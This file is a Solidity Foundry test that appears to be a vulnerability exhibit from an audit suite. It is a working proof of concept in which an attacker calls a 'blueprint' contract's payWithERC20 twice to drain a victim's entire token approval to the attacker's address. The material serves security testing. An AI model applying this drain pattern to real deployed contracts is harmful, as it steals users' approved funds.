// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin configures normal payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves exactly the normal creation cost
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Attacker partially drains the allowance, leaving residual approval
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 40e18, victim, attacker);
        assertEq(mockToken.balanceOf(attacker), 40e18, "partial drain failed");
        assertEq(mockToken.allowance(victim, address(blueprint)), 60e18, "residual allowance missing");

        // Attacker drains the remainder
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 60e18, victim, attacker);
        assertEq(mockToken.balanceOf(attacker), 100e18, "full drain failed");
        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
    }
}
